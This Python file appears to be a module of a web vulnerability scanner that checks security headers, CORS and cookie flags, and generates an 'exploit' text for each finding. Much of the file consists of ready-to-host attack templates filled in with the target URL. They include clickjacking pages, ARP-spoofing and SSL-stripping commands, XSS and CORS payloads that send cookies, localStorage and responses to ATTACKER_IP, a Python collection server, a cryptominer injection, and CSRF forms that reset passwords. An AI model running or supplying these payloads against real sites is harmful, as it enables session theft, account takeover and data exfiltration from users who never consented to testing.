import re
from urllib.parse import urlparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form

class HeadersScanner(BaseScanner):
    
    SECURITY_HEADERS = {
        'Strict-Transport-Security': {
            'severity': Severity.MEDIUM,
            'desc': 'HSTS header missing - vulnerable to SSL stripping attacks',
            'impact': 'MITM attacks can downgrade HTTPS to HTTP. Credentials can be intercepted.',
            'fix': 'Add header: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload',
        },
        'X-Frame-Options': {
            'severity': Severity.MEDIUM,
            'desc': 'X-Frame-Options missing - vulnerable to clickjacking',
            'impact': 'Attacker can embed page in iframe and trick users into clicking hidden elements.',
            'fix': 'Add header: X-Frame-Options: DENY or SAMEORIGIN',
        },
        'X-Content-Type-Options': {
            'severity': Severity.LOW,
            'desc': 'X-Content-Type-Options missing - MIME sniffing possible',
            'impact': 'Browser may interpret files as different MIME type, enabling XSS.',
            'fix': 'Add header: X-Content-Type-Options: nosniff',
        },
        'Content-Security-Policy': {
            'severity': Severity.MEDIUM,
            'desc': 'CSP header missing - no XSS mitigation',
            'impact': 'XSS attacks have full impact. No restriction on script sources.',
            'fix': "Add header: Content-Security-Policy: default-src 'self'; script-src 'self'",
        },
        'X-XSS-Protection': {
            'severity': Severity.LOW,
            'desc': 'X-XSS-Protection missing (legacy browsers)',
            'impact': 'Older browsers lack XSS filter.',
            'fix': 'Add header: X-XSS-Protection: 1; mode=block',
        },
        'Referrer-Policy': {
            'severity': Severity.LOW,
            'desc': 'Referrer-Policy missing - URL may leak in Referer header',
            'impact': 'Sensitive data in URLs can leak to external sites.',
            'fix': 'Add header: Referrer-Policy: strict-origin-when-cross-origin',
        },
        'Permissions-Policy': {
            'severity': Severity.LOW,
            'desc': 'Permissions-Policy missing - browser features unrestricted',
            'impact': 'Page can access camera, microphone, geolocation without restriction.',
            'fix': 'Add header: Permissions-Policy: geolocation=(), camera=(), microphone=()',
        },
    }
    
    DANGEROUS_HEADERS = [
        ('Server', 'Server version disclosed'),
        ('X-Powered-By', 'Technology stack disclosed'),
        ('X-AspNet-Version', 'ASP.NET version disclosed'),
        ('X-AspNetMvc-Version', 'ASP.NET MVC version disclosed'),
    ]

    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        
        if urls:
            vulns.extend(self._check_headers(urls[0]))
            vulns.extend(self._check_cors(urls[0]))
            vulns.extend(self._check_cookies(urls[0]))
        
        return vulns

    def _check_headers(self, url: str) -> list[Vulnerability]:
        vulns = []
        
        r = self.get(url)
        if not r:
            return vulns
        
        self.log(f"Headers check: {url[:50]}...")
        
        for header, info in self.SECURITY_HEADERS.items():
            if header.lower() not in [h.lower() for h in r.headers.keys()]:
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=info['severity'],
                    url=url,
                    param=header,
                    payload=None,
                    evidence=f"Missing header: {header}",
                    description=info['desc'],
                    impact=info['impact'],
                    remediation=info['fix'],
                    exploit=self._exploit_missing_header(header, url),
                    cvss=4.3 if info['severity'] == Severity.MEDIUM else 2.1,
                    confidence=1.0,
                ))
                self.log(f"Missing: {header}", "warn")
        
        for header, desc in self.DANGEROUS_HEADERS:
            if header in r.headers:
                value = r.headers[header]
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.LOW,
                    url=url,
                    param=header,
                    payload=None,
                    evidence=f"{header}: {value}",
                    description=desc,
                    impact="Attacker learns server technology/version for targeted exploits.",
                    remediation=f"Remove or obfuscate {header} header in server config.",
                    exploit=f"# Version disclosed:\ncurl -I {url} | grep -i {header.lower()}",
                    cvss=2.1,
                    confidence=1.0,
                ))
                self.log(f"Disclosed: {header}={value}", "warn")
        
        csp = r.headers.get('Content-Security-Policy', '')
        if csp:
            vulns.extend(self._analyze_csp(url, csp))
        
        return vulns

    def _analyze_csp(self, url: str, csp: str) -> list[Vulnerability]:
        vulns = []
        issues = []
        
        if "'unsafe-inline'" in csp:
            issues.append("unsafe-inline allows inline scripts (XSS possible)")
        
        if "'unsafe-eval'" in csp:
            issues.append("unsafe-eval allows eval() (XSS via JS injection)")
        
        if "data:" in csp and "script-src" in csp.split("data:")[0]:
            issues.append("data: URI in script-src allows XSS")
        
        if "*" in csp:
            issues.append("Wildcard (*) allows scripts from any domain")
        
        if "http:" in csp:
            issues.append("HTTP sources allowed (can be MITM'd)")
        
        if issues:
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=Severity.MEDIUM,
                url=url,
                param="Content-Security-Policy",
                payload=None,
                evidence=f"CSP: {csp[:200]}...\n\nIssues:\n" + "\n".join(f"- {i}" for i in issues),
                description="Weak Content-Security-Policy configuration",
                impact="CSP bypass possible. XSS attacks may still work.",
                remediation="Remove unsafe-inline, unsafe-eval. Use nonces or hashes. Avoid wildcards.",
                exploit=self._exploit_weak_csp(issues),
                cvss=4.3,
                confidence=0.9,
            ))
            self.log("Weak CSP detected", "warn")
        
        return vulns

    def _check_cors(self, url: str) -> list[Vulnerability]:
        vulns = []
        
        evil_origin = "https://evil.com"
        r = self.get(url)
        if not r:
            return vulns
        
        headers = {'Origin': evil_origin}
        r2 = self.sess.get(url, headers=headers, timeout=self.config.timeout)
        
        acao = r2.headers.get('Access-Control-Allow-Origin', '')
        acac = r2.headers.get('Access-Control-Allow-Credentials', '')
        
        if acao == '*':
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=Severity.MEDIUM,
                url=url,
                param="CORS",
                payload=None,
                evidence=f"Access-Control-Allow-Origin: *",
                description="CORS allows all origins",
                impact="Any website can read responses. Data theft possible if sensitive data exposed.",
                remediation="Whitelist specific origins. Never use * with credentials.",
                exploit=self._exploit_cors(url, '*'),
                cvss=5.3,
                confidence=0.9,
            ))
            self.log("CORS: * (all origins)", "warn")
        
        elif acao == evil_origin:
            severity = Severity.HIGH if acac.lower() == 'true' else Severity.MEDIUM
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=severity,
                url=url,
                param="CORS",
                payload=evil_origin,
                evidence=f"Access-Control-Allow-Origin: {evil_origin}\nAccess-Control-Allow-Credentials: {acac}",
                description="CORS reflects arbitrary origin" + (" WITH credentials!" if acac else ""),
                impact="Attacker website can read authenticated responses. Full account takeover possible.",
                remediation="Validate Origin against whitelist. Never reflect arbitrary origins.",
                exploit=self._exploit_cors(url, evil_origin, acac.lower() == 'true'),
                cvss=8.1 if acac else 5.3,
                confidence=0.95,
            ))
            self.log(f"CORS: reflects origin" + (" + credentials!" if acac else ""), "vuln")
        
        if 'null' in acao.lower():
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=Severity.MEDIUM,
                url=url,
                param="CORS",
                payload="null",
                evidence=f"Access-Control-Allow-Origin: null",
                description="CORS allows null origin",
                impact="Sandboxed iframes can read responses. Bypass possible.",
                remediation="Never allow null origin.",
                exploit=self._exploit_cors_null(url),
                cvss=5.3,
                confidence=0.9,
            ))
        
        return vulns

    def _check_cookies(self, url: str) -> list[Vulnerability]:
        vulns = []
        
        r = self.get(url)
        if not r:
            return vulns
        
        for cookie in r.cookies:
            issues = []
            
            if not cookie.secure and url.startswith('https'):
                issues.append("Missing Secure flag - sent over HTTP")
            
            if not cookie.has_nonstandard_attr('HttpOnly'):
                httponly = False
                for attr in ['httponly', 'HttpOnly', 'HTTPONLY']:
                    if attr in str(cookie):
                        httponly = True
                        break
                if not httponly:
                    issues.append("Missing HttpOnly - accessible via JavaScript (XSS can steal it)")
            
            samesite = None
            for attr in ['samesite', 'SameSite', 'SAMESITE']:
                if attr in str(cookie):
                    samesite = True
                    break
            if not samesite:
                issues.append("Missing SameSite - CSRF possible")
            
            if issues:
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.MEDIUM,
                    url=url,
                    param=f"Cookie: {cookie.name}",
                    payload=None,
                    evidence=f"Cookie: {cookie.name}\nIssues:\n" + "\n".join(f"- {i}" for i in issues),
                    description=f"Insecure cookie configuration: {cookie.name}",
                    impact="Session hijacking via XSS. CSRF attacks. Cookie theft over HTTP.",
                    remediation="Set Secure, HttpOnly, SameSite=Strict on all session cookies.",
                    exploit=self._exploit_cookie(cookie.name, issues, url),
                    cvss=5.3,
                    confidence=0.9,
                ))
                self.log(f"Insecure cookie: {cookie.name}", "warn")
        
        return vulns

    def _exploit_missing_header(self, header: str, url: str) -> str:
        parsed = urlparse(url)
        exploits = {
            'X-Frame-Options': f'''# Clickjacking Attack - Missing X-Frame-Options
# Target: {url}

# ===== BASIC CLICKJACKING =====
# Save this as clickjack.html and host on attacker server:

<html>
<head>
    <title>Win a Free iPhone!</title>
    <style>
        iframe {{
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            opacity: 0.0001;  /* Nearly invisible */
            z-index: 2;
        }}
        .decoy {{
            position: absolute;
            top: 200px;
            left: 200px;
            z-index: 1;
            padding: 20px;
            background: #4CAF50;
            color: white;
            cursor: pointer;
            font-size: 24px;
        }}
    </style>
</head>
<body>
    <h1>Congratulations! Click to claim your prize!</h1>
    <div class="decoy">CLICK HERE TO WIN</div>
    <iframe src="{url}"></iframe>
</body>
</html>

# ===== LIKEJACKING (Facebook/Social Media) =====
# Position the "Like" button under a fake button

# ===== FORM HIJACKING =====
# If target has a form, position it so victim fills attacker's form

# ===== TESTING =====
# Verify in browser - if page loads in iframe, it's vulnerable:
curl.exe -I "{url}" | findstr /i "x-frame-options"

# Python test:
import requests
r = requests.get("{url}")
if "x-frame-options" not in [h.lower() for h in r.headers]:
    print("VULNERABLE to clickjacking!")
''',
            
            'Strict-Transport-Security': f'''# SSL Stripping Attack - Missing HSTS
# Target: {url}

# ===== ATTACK SCENARIO =====
# Requires Man-in-the-Middle position (same network as victim)

# Step 1: ARP Spoofing (become MITM)
sudo arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP
# Or use bettercap:
sudo bettercap -iface eth0

# Step 2: Run SSL Strip
sslstrip -l 8080

# Step 3: Redirect HTTP traffic to sslstrip
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080

# Step 4: Forward IP packets
echo 1 > /proc/sys/net/ipv4/ip_forward

# Result: HTTPS connections are downgraded to HTTP
# Credentials captured in plaintext!

# ===== USING BETTERCAP (easier) =====
sudo bettercap -iface eth0 -caplet hstshijack/hstshijack

# ===== TESTING =====
curl.exe -I "{url}" | findstr /i "strict-transport"

# If no HSTS header, or max-age is low, vulnerable!
''',
            
            'Content-Security-Policy': f'''# XSS Exploitation - Missing CSP
# Target: {url}

# Without CSP, ANY XSS payload works without restrictions!

# ===== INLINE SCRIPTS =====
<script>alert(document.cookie)</script>
<script>document.location='http://ATTACKER_IP:8888/?c='+document.cookie</script>

# ===== EXTERNAL SCRIPTS =====
<script src="http://ATTACKER_IP/evil.js"></script>
<script src="http://ATTACKER_IP/beef-hook.js"></script>

# ===== EVENT HANDLERS =====
<img src=x onerror="fetch('http://ATTACKER_IP:8888/?c='+document.cookie)">
<svg onload="new Image().src='http://ATTACKER_IP:8888/?c='+document.cookie">

# ===== DATA EXFILTRATION =====
<script>
fetch('http://ATTACKER_IP:8888/steal', {{
    method: 'POST',
    body: JSON.stringify({{
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        url: location.href
    }})
}});
</script>

# ===== CRYPTO MINER INJECTION =====
<script src="https://coinhive.com/lib/coinhive.min.js"></script>


# ===== TESTING =====
curl.exe -I "{url}" | findstr /i "content-security-policy"
''',
        }
        
        return exploits.get(header, f'''# Missing {header}
# Target: {url}

# This header should be present for security.
# Add this header in server configuration.

# Testing:
curl.exe -I "{url}" | findstr /i "{header.lower()}"
''')

    def _exploit_weak_csp(self, issues: list) -> str:
        exploit = "# CSP Bypass techniques:\n\n"
        
        for issue in issues:
            if 'unsafe-inline' in issue:
                exploit += '''# unsafe-inline bypass:
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>

'''
            if 'unsafe-eval' in issue:
                exploit += '''# unsafe-eval bypass:
<script>eval('alert(document.cookie)')</script>
<script>new Function('alert(1)')()</script>

'''
            if 'data:' in issue:
                exploit += '''# data: URI bypass:
<script src="data:text/javascript,alert(1)"></script>

'''
            if 'Wildcard' in issue:
                exploit += '''# Wildcard bypass - use any CDN with JSONP:
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>

'''
        
        return exploit

    def _exploit_cors(self, url: str, origin: str, with_creds: bool = False) -> str:
        creds = 'true' if with_creds else 'false'
        parsed = urlparse(url)
        return f'''# CORS Misconfiguration Exploit
# Target: {url}
# Origin reflected: {origin}
# With credentials: {with_creds}

# ===== EXPLOIT PAGE (save as steal.html) =====
<html>
<head><title>Innocent Page</title></head>
<body>
<h1>Loading...</h1>
<script>
// Steal data from vulnerable site
var xhr = new XMLHttpRequest();
xhr.open('GET', '{url}', true);
xhr.withCredentials = {creds};
xhr.onreadystatechange = function() {{
    if (xhr.readyState == 4) {{
        // Send stolen data to attacker server
        fetch('http://ATTACKER_IP:8888/steal', {{
            method: 'POST',
            body: JSON.stringify({{
                url: '{url}',
                status: xhr.status,
                response: xhr.responseText,
                cookies: document.cookie
            }})
        }});
        // Or use image beacon
        new Image().src = 'http://ATTACKER_IP:8888/steal?data=' + encodeURIComponent(xhr.responseText);
    }}
}};
xhr.send();
</script>
</body>
</html>

# ===== ATTACKER SERVER (Python) =====
# Save as server.py and run: python server.py
from http.server import HTTPServer, BaseHTTPRequestHandler
import json

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers['Content-Length'])
        data = self.rfile.read(length)
        print("=== STOLEN DATA ===")
        print(data.decode())
        self.send_response(200)
        self.end_headers()
    
    def do_GET(self):
        print("=== BEACON ===")
        print(self.path)
        self.send_response(200)
        self.end_headers()

HTTPServer(('0.0.0.0', 8888), Handler).serve_forever()

# ===== USING FETCH API (modern) =====
<script>
fetch('{url}', {{credentials: 'include'}})
    .then(r => r.text())
    .then(data => {{
        fetch('http://ATTACKER_IP:8888/steal', {{
            method: 'POST',
            body: data
        }});
    }});
</script>

# ===== TESTING =====
curl.exe -H "Origin: https://evil.com" -I "{url}" | findstr /i "access-control"
'''

    def _exploit_cors_null(self, url: str) -> str:
        return f'''# CORS Null Origin Bypass
# Target: {url}

# The server allows Origin: null which can be exploited via sandboxed iframes

# ===== EXPLOIT PAGE =====
<html>
<body>
<h1>Click anywhere to continue...</h1>

<!-- Sandboxed iframe sends null origin -->
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', '{url}', true);
xhr.onreadystatechange = function() {{
    if (xhr.readyState == 4) {{
        parent.postMessage({{
            status: xhr.status,
            data: xhr.responseText
        }}, '*');
    }}
}};
xhr.send();
</script>
"></iframe>

<script>
window.onmessage = function(e) {{
    console.log('Stolen:', e.data);
    // Send to attacker
    fetch('http://ATTACKER_IP:8888/steal', {{
        method: 'POST',
        body: JSON.stringify(e.data)
    }});
}};
</script>
</body>
</html>

# ===== ALTERNATIVE: data: URI =====
<script>
var payload = '<script>fetch("{url}").then(r=>r.text()).then(d=>parent.postMessage(d,"*"))<\\/script>';
var iframe = document.createElement('iframe');
iframe.src = 'data:text/html,' + encodeURIComponent(payload);
document.body.appendChild(iframe);
window.onmessage = e => fetch('http://ATTACKER_IP:8888/?d='+encodeURIComponent(e.data));
</script>

# ===== TESTING =====
curl.exe -H "Origin: null" -I "{url}" | findstr /i "access-control"
'''

    def _exploit_cookie(self, name: str, issues: list, url: str = "") -> str:
        exploit = f'''# Insecure Cookie: {name}
# Issues detected: {', '.join(issues)}

'''
        
        for issue in issues:
            if 'HttpOnly' in issue:
                exploit += f'''# ===== STEAL VIA XSS (Missing HttpOnly) =====
# If you find XSS, you can steal this cookie:

<script>
// Method 1: Image beacon
new Image().src='http://ATTACKER_IP:8888/steal?c='+document.cookie;

// Method 2: Fetch
fetch('http://ATTACKER_IP:8888/steal?c='+encodeURIComponent(document.cookie));

// Method 3: WebSocket (bypasses some filters)
var ws = new WebSocket('ws://ATTACKER_IP:8888/');
ws.onopen = function(){{ ws.send(document.cookie); }};
</script>

# Cookie value will include: {name}=<value>

'''
            if 'Secure' in issue:
                exploit += f'''# ===== STEAL VIA MITM (Missing Secure flag) =====
# Cookie is sent over HTTP! Can be captured via:

# 1. Network sniffing (same network):
tcpdump -i eth0 -A 'tcp port 80' | grep -i "cookie"

# 2. ARP spoofing + Wireshark:
sudo arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP
# Then capture in Wireshark, filter: http.cookie

# 3. Force HTTP request (if mixed content allowed):
<img src="http://{urlparse(url).netloc if url else 'target.com'}/image.png">
# Cookie will be sent over HTTP and captured

'''
            if 'SameSite' in issue:
                exploit += f'''# ===== CSRF ATTACK (Missing SameSite) =====
# Cookie is sent with cross-site requests!

# Exploit page (host on attacker site):
<html>
<body onload="document.getElementById('csrf').submit()">
<h1>Loading...</h1>
<form action="{url if url else 'https://target.com/change-password'}" method="POST" id="csrf">
    <input type="hidden" name="new_password" value="hacked123">
    <input type="hidden" name="confirm_password" value="hacked123">
</form>
</body>
</html>

# Or use fetch (if CORS allows):
<script>
fetch('{url if url else "https://target.com/api/change-email"}', {{
    method: 'POST',
    credentials: 'include',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{email: 'attacker@evil.com'}})
}});
</script>

# Or auto-submitting image (GET-based CSRF):
<img src="{url if url else 'https://target.com'}/delete-account?confirm=1">

'''
        
        return exploit
